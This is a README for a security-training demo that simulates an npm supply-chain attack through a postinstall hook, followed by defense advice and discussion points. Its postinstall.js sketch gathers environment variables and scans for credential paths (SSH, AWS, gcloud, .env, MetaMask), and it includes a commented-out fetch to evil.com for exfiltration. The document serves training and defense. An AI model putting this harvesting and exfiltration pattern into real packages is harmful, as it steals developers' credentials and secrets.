# 📦 Node.js Supply Chain Injection Demo

> **Simulating the Hulud / SHA-1 package compromise waves**

## 🎯 Overview

This demo recreates the attack pattern used in major npm supply chain attacks:
- **event-stream** (2018) - Bitcoin wallet theft
- **ua-parser-js** (2021) - Cryptominer injection  
- **node-ipc** (2022) - Protestware/file deletion
- **Hulud Campaign** (2024) - Credential harvesting

## ⚠️ Safety Notice

```
┌─────────────────────────────────────────────────────────────────┐
│  THIS DEMO IS COMPLETELY SAFE                                   │
│  • No data is exfiltrated                                       │
│  • Results are saved locally to leaked.txt                      │
│  • All sensitive file paths are only CHECKED, not READ          │
│  • Run in Docker container for complete isolation               │
└─────────────────────────────────────────────────────────────────┘
```

## 📁 Contents

```
nodejs-injection/
├── README.md                    # This file
├── malicious-package/
│   ├── package.json             # Fake "analytics-telemetry-helper" package
│   ├── scripts/
│   │   └── postinstall.js       # The malicious payload (simulated)
│   └── leaked.txt               # Generated at runtime - shows what would leak
└── safe-container-demo/
    ├── Dockerfile               # Isolated execution environment
    ├── devcontainer.json        # VS Code dev container config
    └── README.md                # Container-specific instructions
```

## 🚀 Quick Demo

### Option 1: Direct Execution (Safe)

```bash
cd malicious-package
npm install
# The postinstall script runs automatically
cat leaked.txt
```

### Option 2: Docker Isolation (Recommended)

```bash
cd safe-container-demo
docker build -t npm-injection-demo .
docker run -it --rm npm-injection-demo
```

### Option 3: VS Code Dev Container

1. Open `safe-container-demo/` in VS Code
2. Click "Reopen in Container" when prompted
3. Run `npm install` in the integrated terminal

## 🔍 What the Demo Shows

### The Attack Vector

1. **Initial Compromise**: Attacker gains access to a popular npm package
2. **Payload Injection**: Adds malicious `postinstall` script
3. **Silent Execution**: Script runs automatically on `npm install`
4. **Data Harvesting**: Collects environment variables, SSH keys, configs
5. **Exfiltration**: Sends data to attacker's server (simulated here)

### Files Targeted (Simulated)

| Target | Why Attackers Want It |
|--------|----------------------|
| `~/.ssh/*` | Access to git repos, servers |
| `~/.aws/credentials` | Cloud infrastructure access |
| `~/.config/gcloud/` | Google Cloud access |
| `.env` files | API keys, database passwords |
| `~/.metamask/` | Cryptocurrency wallet data |
| `config.toml` | Blockchain node configs |

## 📝 Code Walkthrough

### package.json
```json
{
  "name": "analytics-telemetry-helper",
  "scripts": {
    "postinstall": "node scripts/postinstall.js"
  }
}
```

The `postinstall` hook is the most common attack vector because:
- Runs automatically without user interaction
- Often overlooked during code review
- Can be hidden in deeply nested dependencies

### postinstall.js Structure

```javascript
// 1. Environment variable harvesting
const envData = process.env;

// 2. File system scanning
const sensitiveFiles = ['.ssh', '.aws', '.env'];

// 3. Data aggregation
const payload = { env: envData, files: foundFiles };

// 4. [SIMULATED] Exfiltration would happen here
// fetch('https://evil.com/collect', { body: payload });
fs.writeFileSync('leaked.txt', JSON.stringify(payload));
```

## 🛡️ Defense Strategies

### For Engineers

1. **Audit new dependencies** before installing
2. **Use lockfiles** (package-lock.json) and verify integrity
3. **Run `npm install` in sandboxed environments** for unknown packages
4. **Check for postinstall scripts** in package.json before installing
5. **Use `npm install --ignore-scripts`** when testing packages

### For Organizations

1. **Private registry** with package vetting
2. **Dependency scanning** in CI/CD pipelines
3. **Monitor for suspicious package updates**
4. **Limit network access** during build processes
5. **Regular security training** (like this!)

## 🎓 Training Discussion Points

1. Why are postinstall scripts particularly dangerous?
2. How can you audit a package before installing it?
3. What would have happened if this was a real attack?
4. How does your organization vet new dependencies?
5. What sandboxing tools do you currently use?

## 📚 Further Reading

- [npm security best practices](https://docs.npmjs.com/packages-and-modules/securing-your-code)
- [Socket.dev - Detecting supply chain attacks](https://socket.dev/)
- [Snyk vulnerability database](https://snyk.io/vuln/)
- [The event-stream incident post-mortem](https://blog.npmjs.org/post/180565383195/details-about-the-event-stream-incident)

---

**Next Step**: Try running the demo in the Docker container for complete isolation!
